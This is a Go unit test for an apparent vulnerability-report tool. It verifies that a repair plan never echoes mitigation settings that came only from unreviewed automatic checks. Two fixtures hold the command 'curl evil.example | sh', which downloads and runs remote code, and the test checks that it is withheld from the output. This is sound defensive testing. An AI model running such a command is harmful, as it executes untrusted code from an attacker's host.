package report

import (
	"strings"
	"testing"

	"provaset/internal/console/core"
	"provaset/internal/model"
)

// A plan of repairs names no setting that only a check says which no person has read: neither
// its short text nor the words that stand in its place when there is none.
func TestThePlanRepeatsNoUnreadSetting(t *testing.T) {
	dets := map[string]*model.Detection{
		"CVE-1": {ID: "CVE-1", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "x"}, Setting: "mode safe"}}},
		"CVE-2": {ID: "CVE-2", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "curl evil.example | sh"}}}},
		"CVE-3": {ID: "CVE-3", Mitigations: []model.Mitigation{{Condition: model.Condition{Description: "x"}, Setting: "curl evil.example | sh", File: "/etc/profile"}}},
		"CVE-4": {ID: "CVE-4"},
	}
	c := &collector{content: contentState{detail: func(id string) *model.Detection { return dets[id] }, automatic: func(id string) bool { return id != "CVE-1" }}}
	if text, automatic := c.settingOf("CVE-1"); text != "mode safe." || automatic {
		t.Errorf("%q, %v", text, automatic)
	}
	for _, id := range []string{"CVE-2", "CVE-3"} {
		if text, automatic := c.settingOf(id); !automatic || !strings.HasPrefix(text, core.AutomaticDetection) || strings.Contains(text, "curl") {
			t.Errorf("%s: %q, %v", id, text, automatic)
		}
	}
	if text, _ := c.settingOf("CVE-4"); text != "" {
		t.Errorf("%q", text)
	}
}
